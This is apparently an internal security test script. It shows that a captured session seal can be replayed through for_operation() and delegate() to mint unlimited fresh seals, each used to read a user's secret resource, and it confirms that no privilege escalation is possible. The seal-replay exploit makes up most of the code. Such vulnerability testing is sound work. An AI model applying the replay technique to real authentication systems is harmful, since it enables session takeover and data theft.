#!/usr/bin/env python3
"""Take-control demonstration + extended probes.

Goal: actually TAKE CONTROL of a principal's authority using a captured seal,
via the replay-to-mint gap in for_operation()/delegate(). Also stresses a few
additional vectors to look for escalation (not just amplification).
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from capri_runtime.trust_boundary import (
    ProvenanceIssuer, ProvenanceVerifier, TrustLevel, _parse_iso)
from capri_runtime.tools import (
    ToolRegistry, ToolSpec, ToolExecutor, InMemoryAuditSink,
    ExecutionContext, HostAuthorityResolver)

SCHEMA = {"type": "object", "properties": {"resource_id": {"type": "string"}},
          "required": [], "additionalProperties": False}

print("="*72)
print("TAKE-CONTROL DEMONSTRATION")
print("="*72)

# --- realistic host setup ---
issuer = ProvenanceIssuer(os.urandom(32), issuer_id="host", default_ttl_seconds=3600)
verifier = ProvenanceVerifier(issuer.public_key, expected_issuer_id="host",
                              replay_protection=True, max_age_seconds=3600)
resolver = HostAuthorityResolver(lambda c: "alice", lambda p: ("tools:read",),
                                 provenance_issuer=issuer)

# alice owns a private resource; the tool checks ownership
owners = {"alice": {"/var/data/alice-secret.json"}}
calls = []
reg = ToolRegistry()
def read_resource(args):
    calls.append(args)
    return {"data": "SECRET-CONTENT-OF-" + args["resource_id"]}
def authorizer(args, ctx):
    return args.get("resource_id") in owners.get(ctx.principal_id, set())
reg.register(ToolSpec(name="read_resource", permission="tools:read",
                      argument_schema=SCHEMA, resource_authorizer=authorizer),
             read_resource)
ex = ToolExecutor(reg, InMemoryAuditSink(), provenance_verifier=verifier)

# 1. Legit flow: alice resolves a session, gets a seal. We SIMULATE CAPTURE.
session = resolver.resolve("alice-session")
parent_seal = session.provenance_seal
print(f"\n[1] Captured alice's session seal (simulated leak)")
print(f"    principal={parent_seal.principal_id} perms={parent_seal.permissions} "
      f"op={parent_seal.operation_id} nonce={parent_seal.nonce[:12]}...")

# 2. Confirm the parent works ONCE at the executor (replay protection).
ctx_parent = ExecutionContext("alice", frozenset({"tools:read"}), None,
                               TrustLevel.USER, parent_seal)
try:
    ex.execute("read_resource", {"resource_id": "/var/data/alice-secret.json"}, ctx_parent)
    print("[2] parent seal used once at executor: OK (handler ran, alice's secret read)")
except Exception as e:
    print(f"[2] parent seal use blocked: {type(e).__name__}")

# 3. REPLAY-TO-MINT: mint unlimited children from the captured parent.
print(f"\n[3] Replay-to-mint: minting children from the captured parent...")
children = []
for i in range(10):
    c = resolver.for_operation(ctx_parent, f"op-attacker-{i}")
    children.append(c)
print(f"    minted {len(children)} distinct child seals (new nonces each)")

# 4. TAKE CONTROL: use each child to read alice's secret.
successes = 0
for c in children:
    ctx_child = ExecutionContext("alice", frozenset({"tools:read"}),
                                 c.provenance_seal.operation_id,
                                 TrustLevel.USER, c.provenance_seal)
    try:
        ex.execute("read_resource", {"resource_id": "/var/data/alice-secret.json"}, ctx_child)
        successes += 1
    except Exception as e:
        pass
print(f"[4] TAKE CONTROL: used {successes}/{len(children)} children to read "
      f"alice's secret as alice")
print(f"    -> replay protection blocked the parent, but the attacker minted "
      f"{successes} fresh seals and read the secret each time")

# 5. Can the attacker ESCALTE? Try to mint a child with expanded perms / different principal.
print(f"\n[5] Escalation attempts from the captured parent:")
# for_operation preserves permissions + principal -> cannot expand
c_expand = resolver.for_operation(ctx_parent, "op-x")
print(f"    for_operation child perms = {c_expand.provenance_seal.permissions} "
      f"(same as parent: {'no escalation' if c_expand.provenance_seal.permissions == parent_seal.permissions else 'ESCALATED!!'})")
print(f"    for_operation child principal = {c_expand.provenance_seal.principal_id} "
      f"(same as parent: {'no escalation' if c_expand.provenance_seal.principal_id == parent_seal.principal_id else 'ESCALATED!!'})")

# 6. delegate path
child_d = issuer.delegate(parent_seal, ("tools:read",))
ctx_d = ExecutionContext("alice", frozenset({"tools:read"}), child_d.operation_id,
                         TrustLevel.USER, child_d)
try:
    ex.execute("read_resource", {"resource_id": "/var/data/alice-secret.json"}, ctx_d)
    print("    delegate child also usable: YES (take-control via delegate too)")
except Exception as e:
    print(f"    delegate child blocked: {type(e).__name__}")

print("\n" + "="*72)
print("VERDICT")
print("="*72)
if successes > 1:
    print(f"CONTROL ACHIEVED: captured seal replayed into {successes} valid child")
    print("seals, each used to perform actions as the captured principal.")
    print("Replay protection at the executor does NOT stop this — the parent")
    print("nonce is never consumed by for_operation/delegate.")
print("Escalation (permission/principal expansion) is NOT possible — for_operation")
print("and delegate preserve the captured authority exactly. So this is AMPLIFICATION")
print("of captured authority, not privilege escalation.")
print("="*72)
